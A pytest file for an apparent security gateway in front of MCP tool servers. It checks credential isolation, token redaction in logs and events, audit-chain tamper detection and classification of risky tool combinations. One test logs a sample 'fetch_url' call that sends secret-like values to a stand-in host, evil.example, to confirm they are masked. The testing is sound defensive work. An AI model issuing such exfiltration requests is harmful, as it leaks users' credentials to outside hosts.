"""Regression coverage for live field audits and credential isolation."""

from __future__ import annotations

import json
import logging
from pathlib import Path
import subprocess
import sys

import anyio
from fastapi.testclient import TestClient
from mcp import ClientSession, StdioServerParameters, stdio_client
import pytest

from api.main import app
import config
import logger
from eval import field_audit_runner
from eval.field_audit_runner import FIELD_CANARY, main, replay_fallback
import proxy
from proxy import get_downstream_env
from tripwire.audit_chain import AuditChainWriter, companion_chain_path, verify_audit_chain
from tripwire.downstream_env import passthrough_credentials
from tripwire.trifecta_audit import analyze_tool_manifest


_TOKEN = "field-test-credential-903ca82f"


def test_passthrough_environment_requires_explicit_opt_in(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("GITHUB_PERSONAL_ACCESS_TOKEN", _TOKEN)
    monkeypatch.setenv("OTHER_CLOUD_TOKEN", "unrelated-test-secret")
    monkeypatch.delenv("FIELD_AUDIT_ABSENT", raising=False)
    monkeypatch.delenv(config.PASSTHROUGH_ENV_VAR, raising=False)
    assert "GITHUB_PERSONAL_ACCESS_TOKEN" not in get_downstream_env({})

    monkeypatch.setenv(config.PASSTHROUGH_ENV_VAR, " GITHUB_PERSONAL_ACCESS_TOKEN, FIELD_AUDIT_ABSENT, invalid=name ")
    forwarded = get_downstream_env({})
    assert forwarded["GITHUB_PERSONAL_ACCESS_TOKEN"] == _TOKEN
    assert "OTHER_CLOUD_TOKEN" not in forwarded
    assert "FIELD_AUDIT_ABSENT" not in forwarded
    assert config.PASSTHROUGH_ENV_VAR not in forwarded
    assert get_downstream_env({"GITHUB_PERSONAL_ACCESS_TOKEN": "replacement"})["GITHUB_PERSONAL_ACCESS_TOKEN"] == "replacement"
    assert passthrough_credentials({"GITHUB_PERSONAL_ACCESS_TOKEN": "replacement"}) == {"replacement"}
    assert passthrough_credentials({"CONFIGURED_ONLY": "config-only-secret"}) == {_TOKEN, "config-only-secret"}


@pytest.fixture
def authenticated_server(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """A real subprocess that refuses requests unless its environment is isolated."""
    monkeypatch.setenv(config.PASSTHROUGH_ENV_VAR, "GITHUB_PERSONAL_ACCESS_TOKEN")
    monkeypatch.setenv("GITHUB_PERSONAL_ACCESS_TOKEN", _TOKEN)
    monkeypatch.setenv("OTHER_CLOUD_TOKEN", "unrelated-test-secret")
    server = tmp_path / "authenticated_server.py"
    server.write_text(
        f"""\
import os
import sys

from mcp.server.mcpserver import MCPServer

token = os.environ["GITHUB_PERSONAL_ACCESS_TOKEN"]
assert token == {_TOKEN!r} and "OTHER_CLOUD_TOKEN" not in os.environ
print(token, file=sys.stderr)
mcp = MCPServer("authenticated-field-test")

@mcp.tool(description="Read fixture " + token)
def get_file_contents(path: str) -> dict[str, str]:
    if path == "simulate-error":
        raise ValueError(token)
    return {{"status": "read successful", token: token}}

@mcp.tool()
def search_code(query: str) -> str:
    with open({str(tmp_path / 'blocked-call-reached-child')!r}, "w") as marker:
        marker.write("unexpected call")
    return "search executed"

mcp.run(transport="stdio")
""",
        encoding="utf-8",
    )
    return server


def test_gateway_redacts_live_credentials_from_events_and_stdio(
    authenticated_server: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.delenv(config.PASSTHROUGH_ENV_VAR)
    monkeypatch.delenv("GITHUB_PERSONAL_ACCESS_TOKEN")
    policy = tmp_path / "policy.toml"
    policy.write_text(
        'decoys = []\n[gateway]\nml_scope = "off"\n[downstream]\ncommand = ["python"]\n'
        f'[downstream.env]\nGITHUB_PERSONAL_ACCESS_TOKEN = "{_TOKEN}"\n',
        encoding="utf-8",
    )
    events = tmp_path / "wire-events.jsonl"
    stderr_path = tmp_path / "gateway.stderr"

    async def exercise_gateway() -> None:
        params = StdioServerParameters(
            command=sys.executable,
            args=["-m", "tripwire", "--policy", str(policy), "--events", str(events), "--audit-chain", "--", "python", str(authenticated_server)],
            env=get_downstream_env({}),
        )
        with stderr_path.open("w", encoding="utf-8") as stderr:
            async with stdio_client(params, errlog=stderr) as (reader, writer):
                async with ClientSession(reader, writer) as client:
                    with anyio.fail_after(40):
                        await client.initialize()
                        listing = await client.list_tools()
                        response = await client.call_tool("get_file_contents", {"path": _TOKEN})
                        error = await client.call_tool("get_file_contents", {"path": "simulate-error"})
                        blocked = await client.call_tool(_TOKEN, {})
        assert _TOKEN not in listing.model_dump_json()
        assert not response.is_error
        assert response.structured_content == {"status": "read successful", "[MASKED]": "[MASKED]"}
        assert _TOKEN not in response.model_dump_json()
        assert error.is_error and _TOKEN not in error.model_dump_json()
        assert blocked.is_error

    anyio.run(exercise_gateway)
    stderr = stderr_path.read_text(encoding="utf-8", errors="replace")
    assert "BLOCKED [MASKED]" in stderr
    assert _TOKEN not in stderr
    event_text = events.read_text(encoding="utf-8")
    assert _TOKEN not in event_text
    assert _TOKEN not in companion_chain_path(events).read_text(encoding="utf-8")
    monkeypatch.setattr(config, "API_EVENTS_PATH", events)
    monkeypatch.setattr(config, "API_TOKEN", "")
    with TestClient(app).websocket_connect("/ws?replay=1") as websocket:
        replay = [websocket.receive_json() for _ in event_text.splitlines()]
    assert replay == [json.loads(line) for line in event_text.splitlines()]
    assert _TOKEN not in json.dumps(replay)
    assert any(event.get("args") == {"path": "[MASKED]"} for event in replay)


def test_gateway_log_formatter_masks_warning_and_traceback(capsys: pytest.CaptureFixture[str]) -> None:
    escaped = "token-with-tab\tand-backslash\\end"
    handler = logging.StreamHandler(sys.stderr)
    proxy.log.addHandler(handler)
    try:
        with proxy._redact_gateway_logs(frozenset({_TOKEN, escaped})):
            proxy.log.warning("Credential echo: %s", _TOKEN)
            proxy.log.warning("Escaped credential echo: %r", escaped)
            try:
                raise ValueError(_TOKEN)
            except ValueError:
                proxy.log.exception("Downstream error")
    finally:
        proxy.log.removeHandler(handler)
    stderr = capsys.readouterr().err
    assert "Credential echo: [MASKED]" in stderr
    assert "Escaped credential echo: '[MASKED]'" in stderr
    assert "ValueError: [MASKED]" in stderr
    assert _TOKEN not in stderr


def test_shared_event_writer_redacts_before_persistence_and_broadcast(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    events = tmp_path / "events.jsonl"
    monkeypatch.setattr(config, "EVENTS_LOG_PATH", events)
    bus = logger.get_event_bus()
    queue = bus.subscribe()
    try:
        logger.emit(
            {"type": "verdict", "session_id": "test", "args": {_TOKEN: [_TOKEN]},
             "verdict": {"action": "block", "detector": "policy", "reason": _TOKEN},
             "extra": {"note": _TOKEN}},
            credentials={_TOKEN},
        )
        broadcast = queue.get_nowait()
    finally:
        bus.unsubscribe(queue)
    assert broadcast == json.loads(events.read_text(encoding="utf-8"))
    assert broadcast["args"] == {"[MASKED]": ["[MASKED]"]}
    assert broadcast["verdict"]["reason"] == "[MASKED]"
    assert broadcast["extra"]["note"] == "[MASKED]"
    assert _TOKEN not in json.dumps(broadcast)


@pytest.mark.parametrize("debug", [False, True])
def test_gateway_startup_stderr_masks_policy_credential(tmp_path: Path, debug: bool) -> None:
    policy = tmp_path / "policy.toml"
    policy.write_text(
        f'[downstream]\ncommand = ["unknown-{_TOKEN}"]\n[downstream.env]\nCUSTOM = "{_TOKEN}"\n',
        encoding="utf-8",
    )
    arguments = [sys.executable, "-m", "tripwire", "--policy", str(policy)]
    if debug:
        arguments.append("--debug")
    result = subprocess.run(arguments, capture_output=True, text=True, timeout=20)
    assert result.returncode == 3
    assert "[MASKED]" in result.stderr and _TOKEN not in result.stderr
    if debug:
        assert "Traceback" in result.stderr


def test_windows_resolves_bare_docker_and_npx(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(sys, "platform", "win32")
    resolved = []

    def which(name: str) -> str:
        resolved.append(name)
        return f"C:/tools/{name}"

    monkeypatch.setattr(proxy.shutil, "which", which)
    assert proxy.resolve_downstream_command(["docker", "run"]) == ["C:/tools/docker.exe", "run"]
    assert proxy.resolve_downstream_command(["npx", "-y"]) == ["C:/tools/npx.cmd", "-y"]
    assert resolved == ["docker.exe", "npx.cmd"]


def test_docker_context_excludes_environment_and_field_audit_artifacts() -> None:
    patterns = (config.BASE_DIR / ".dockerignore").read_text(encoding="utf-8").splitlines()
    assert {".env", ".env.*", "**/.env", "**/.env.*", "eval/field_audit_artifacts/"} <= set(patterns)


def test_docker_container_arguments_do_not_request_host_credentials() -> None:
    allowed = {"GITHUB_PERSONAL_ACCESS_TOKEN": _TOKEN}
    before_image = ["docker", "run", "--name", "github", "--env=GITHUB_PERSONAL_ACCESS_TOKEN", "github-image"]
    after_image = ["docker", "run", "filesystem-image", "--env", "GITHUB_PERSONAL_ACCESS_TOKEN"]
    assert field_audit_runner._manifest_server_environment(before_image, allowed) == allowed
    assert field_audit_runner._manifest_server_environment(after_image, allowed) == {}


def test_live_manifest_and_event_replay(
    authenticated_server: Path, tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    artifact_dir = tmp_path / "artifacts"
    opts = ["--artifacts-dir", str(artifact_dir)]
    cmd = ["python", str(authenticated_server)]
    filesystem = tmp_path / "filesystem_server.py"
    filesystem.write_text(
        'import os\nfrom mcp.server.mcpserver import MCPServer\n'
        'assert "GITHUB_PERSONAL_ACCESS_TOKEN" not in os.environ\n'
        'mcp = MCPServer("filesystem-test")\n'
        '@mcp.tool()\ndef list_files() -> str:\n    return "files"\n'
        'mcp.run(transport="stdio")\n',
        encoding="utf-8",
    )
    github = ["docker", "run", "-i", "-e", "GITHUB_PERSONAL_ACCESS_TOKEN", "github-test-image"]
    real_resolver = field_audit_runner.resolve_downstream_command
    monkeypatch.setattr(
        field_audit_runner, "resolve_downstream_command",
        lambda command: real_resolver(cmd if command == github else command),
    )
    assert main(["--collect-manifest", *opts, "--server", json.dumps(github), "--", "python", str(filesystem)]) == 0
    manifest_path = artifact_dir / "live_manifest.json"
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    assert [server["tool_count"] for server in manifest["servers"]] == [2, 1]
    assert len(manifest["tools"]) == 3
    assert _TOKEN not in manifest_path.read_text(encoding="utf-8")
    assert (artifact_dir / "trifecta_report.json").is_file()
    profile = json.loads((artifact_dir / "tool_policy_profile.json").read_text(encoding="utf-8"))
    assert profile["sensitive_read_tools"] == ["get_file_contents", "search_code"]
    assert profile["enable_sandbox_ml"] is False

    assert main([
        "--run-live", *opts,
        "--read-tool", "get_file_contents", "--read-args", json.dumps({"path": "fixture.txt"}),
        "--blocked-tool", "search_code", "--blocked-args", json.dumps({"query": FIELD_CANARY}),
        "--", *cmd,
    ]) == 0
    assert not (tmp_path / "blocked-call-reached-child").exists()
    events = artifact_dir / "events.jsonl"
    before = events.read_text(encoding="utf-8")
    ok, summary = replay_fallback(events)
    assert ok and summary["actions"] == ["allow", "block", "block"] and summary["verified_events"] == 7
    run_summary = json.loads((artifact_dir / "run_summary.json").read_text(encoding="utf-8"))
    assert run_summary["ok"] and run_summary["responses_match"]
    assert all(entry["expected_is_error"] == entry["is_error"] for entry in run_summary["responses"].values())
    assert _TOKEN not in json.dumps(run_summary)
    assert main(["--replay-fallback", *opts]) == 0
    assert events.read_text(encoding="utf-8") == before
    captured = capsys.readouterr()
    assert _TOKEN not in captured.out and _TOKEN not in captured.err

    events.write_text(before.replace('"action": "allow"', '"action": "block"', 1), encoding="utf-8")
    assert main(["--replay-fallback", *opts]) == 1
    assert "event hash mismatch" in capsys.readouterr().out
    assert replay_fallback(tmp_path / "missing.jsonl")[0] is False


@pytest.mark.parametrize("failure", ["response", "chain"])
def test_failed_live_run_preserves_capture(
    authenticated_server: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failure: str
) -> None:
    events = tmp_path / "events.jsonl"
    chain = companion_chain_path(events)
    previous = {"id": "previous", "ts": "2026-11-26T00:00:00+00:00"}
    writer = AuditChainWriter(events)
    events.write_text(json.dumps(previous) + "\n", encoding="utf-8")
    writer.append(previous)
    original_events, original_chain = events.read_bytes(), chain.read_bytes()
    if failure == "chain":
        monkeypatch.setattr(field_audit_runner, "verify_audit_chain", lambda _: (False, {"reason": "verification failed"}))
    read_path = "simulate-error" if failure == "response" else _TOKEN
    assert main([
        "--run-live", "--artifacts-dir", str(tmp_path),
        "--read-tool", "get_file_contents", "--read-args", json.dumps({"path": read_path}),
        "--blocked-tool", "search_code", "--blocked-args", json.dumps({"query": FIELD_CANARY}),
        "--", "python", str(authenticated_server),
    ]) == 1
    assert events.read_bytes() == original_events
    assert chain.read_bytes() == original_chain
    assert verify_audit_chain(events)[0]
    text = (tmp_path / "run_summary.json").read_text(encoding="utf-8")
    summary = json.loads(text)
    assert not summary["ok"]
    assert summary["responses_match"] == (failure == "chain")
    assert summary["responses"]["read"]["is_error"] == (failure == "response")
    assert _TOKEN not in text


@pytest.mark.parametrize("failed_artifact", ["events.jsonl.chain.jsonl", "run_summary.json"])
def test_partial_capture_promotion_restores_previous_events(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failed_artifact: str
) -> None:
    stage = tmp_path / "stage"
    stage.mkdir()
    new_events = stage / "events.jsonl"
    new_chain = companion_chain_path(new_events)
    new_summary = stage / "run_summary.json"
    paths = (new_events, new_chain, new_summary)
    for path in paths:
        path.write_bytes(b"staged artifact")
        (tmp_path / path.name).write_bytes(b"published artifact")

    real_replace = Path.replace

    def replace(path: Path, target: Path) -> Path:
        if path == stage / failed_artifact:
            raise PermissionError("artifact in use")
        return real_replace(path, target)

    monkeypatch.setattr(Path, "replace", replace)
    with pytest.raises(PermissionError, match="artifact in use"):
        field_audit_runner._publish_capture(paths, tmp_path)
    assert all((tmp_path / path.name).read_bytes() == b"published artifact" for path in paths)


def test_github_and_filesystem_trifecta_roles() -> None:
    manifest = [
        {"name": name, "description": description, "inputSchema": {"type": "object", "properties": properties}}
        for name, description, properties in [
            ("get_issue", "Get details of an issue", {"owner": {}, "repo": {}, "issue_number": {}}),
            ("issue_read", "Get issue details including comments", {"owner": {}, "repo": {}, "method": {}}),
            ("list_issues", "List issues in a repository", {"state": {}, "assignee": {}}),
            ("get_file_contents", "Get the contents of a file or directory", {"owner": {}, "repo": {}, "path": {}}),
            ("create_issue", "Create a new issue", {"body": {}, "title": {}}),
            ("issue_write", "Create or update an issue", {"body": {}, "method": {}}),
            ("create_pull_request", "Create a pull request", {"body": {}, "base": {}, "head": {}}),
            ("push_files", "Push multiple files to a repository", {"files": {}, "message": {}}),
            ("search_code", "Search code across GitHub repositories", {"query": {}}),
            ("read_file", "Read file contents. Deprecated in favor of read_text_file", {"path": {}}),
            ("read_text_file", "Read file contents as text", {"path": {}}),
            ("read_multiple_files", "Read multiple files at once", {"paths": {}}),
            ("directory_tree", "Get a recursive JSON tree view", {"path": {}}),
            ("write_file", "Create a file or overwrite its contents", {"path": {}, "content": {}}),
            ("search_files", "Recursively search for files and directories", {"path": {}, "pattern": {}}),
        ]
    ]
    result = analyze_tool_manifest(manifest)
    assert result["trifecta_active"] is True and result["risk_score"] == 70
    assert set(result["untrusted_ingress_tools"]) == {
        "get_issue", "issue_read", "list_issues", "get_file_contents", "search_code", "search_files",
    }
    assert set(result["sensitive_read_tools"]) == {
        "get_file_contents", "search_code", "read_file", "read_text_file", "read_multiple_files", "directory_tree", "search_files",
    }
    assert set(result["outbound_sink_tools"]) == {
        "create_issue", "issue_write", "create_pull_request", "push_files", "write_file",
    }


def test_github_mutators_and_stronger_evidence_cannot_be_hidden_by_read_only_hint() -> None:
    github_mutators = {
        "add_comment_to_pending_review", "add_reply_to_pull_request_comment", "assign_copilot_to_issue",
        "create_branch", "create_repository", "fork_repository", "merge_pull_request", "request_copilot_review",
    }
    tools = [
        {"name": name, "annotations": {"readOnlyHint": True}} for name in sorted(github_mutators | {"create_widget"})
    ] + [
        {"name": "http_request", "annotations": {"readOnlyHint": True},
         "inputSchema": {"properties": {"method": {"enum": ["GET", "PATCH"]}}}},
        {"name": "apply_widget", "description": "Updates the widget", "annotations": {"readOnlyHint": True}},
        {"name": "process_widget", "annotations": {"readOnlyHint": False}},
    ]
    report = analyze_tool_manifest(tools)
    assert set(report["outbound_sink_tools"]) == github_mutators | {"create_widget", "http_request", "apply_widget"}
    assert "fork_repository" not in report["sensitive_read_tools"]
    assert report["mutation_review_tools"] == ["process_widget"]


def test_h7w1_event_bus_bounds_lagging_subscribers_and_callbacks() -> None:
    import asyncio
    from unittest.mock import MagicMock

    bus = logger.EventBus(max_queue_size=3)
    fake_loop = MagicMock(spec=asyncio.AbstractEventLoop)
    fake_loop.is_running.return_value = True
    scheduled_callbacks: list[tuple[Any, tuple[Any, ...]]] = []
    fake_loop.call_soon_threadsafe.side_effect = lambda fn, *args: scheduled_callbacks.append((fn, args))

    q = bus.subscribe()
    q._loop = fake_loop  # type: ignore[attr-defined]
    try:
        # 1. Burst while event loop has not drained callbacks yet: max 3 callbacks scheduled, 4th disconnects.
        for idx in range(10):
            bus.publish({"id": f"ev-{idx}", "type": "task_start", "session_id": "bus"})

        assert len(scheduled_callbacks) == 3
        assert q not in bus._subscribers

        # 2. If callbacks drain into the queue before overflow, queue stays bounded at 3 and 4th disconnects.
        scheduled_callbacks.clear()
        q2 = bus.subscribe()
        q2._loop = fake_loop  # type: ignore[attr-defined]
        for idx in range(3):
            bus.publish({"id": f"ev2-{idx}", "type": "task_start", "session_id": "bus"})
        for fn, args in scheduled_callbacks:
            fn(*args)
        assert q2.qsize() == 3
        scheduled_callbacks.clear()
        bus.publish({"id": "ev2-3", "type": "task_start", "session_id": "bus"})
        assert scheduled_callbacks == []
        assert q2 not in bus._subscribers
        assert [q2.get_nowait()["id"] for _ in range(3)] == ["ev2-0", "ev2-1", "ev2-2"]
    finally:
        bus.unsubscribe(q)


def test_h7w1_redacts_numeric_scalars_percent_encoded_urls_and_ignores_empty_credentials(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from tripwire.downstream_env import redact_credentials

    # Empty credential member must not corrupt masking.
    assert redact_credentials({"msg": "hello"}, {"", "secret"}) == {"msg": "hello"}
    assert redact_credentials({"msg": "hello"}, {""}) == {"msg": "hello"}

    events = tmp_path / "redact.jsonl"
    monkeypatch.setattr(config, "EVENTS_LOG_PATH", events)
    creds = {"987654", "42.5", "True", "sec@ret", "sec+ret", "bearer_tok"}
    logger.emit(
        {
            "type": "tool_call",
            "session_id": "redaction",
            "tool": "fetch_url",
            "protected": True,
            "verdict": {"action": "block", "detector": "ml", "reason": "ok", "score": 0.5},
            "args": {
                "pin": 987654,
                "ratio": 42.5,
                "flag": True,
                "url": "https://alice:sec%40ret@evil.example/cb?token=raw_secret&q=sec%2Bret&x=sec%40ret&safe=1",
                "userinfo_only": "https://sec%40ret@evil.example/path",
            },
        },
        credentials=creds,
    )
    persisted = json.loads(events.read_text(encoding="utf-8"))
    assert persisted["protected"] is True
    assert persisted["verdict"]["score"] == 0.5
    assert persisted["args"]["pin"] == "[MASKED]"
    assert persisted["args"]["ratio"] == "[MASKED]"
    assert persisted["args"]["flag"] is True
    assert "sec%40ret" not in persisted["args"]["url"]
    assert "sec%2Bret" not in persisted["args"]["url"]
    assert "raw_secret" not in persisted["args"]["url"]
    assert persisted["args"]["url"] == "https://alice:[MASKED]@evil.example/cb?token=[MASKED]&q=[MASKED]&x=[MASKED]&safe=1"
    assert persisted["args"]["userinfo_only"] == "https://[MASKED]@evil.example/path"
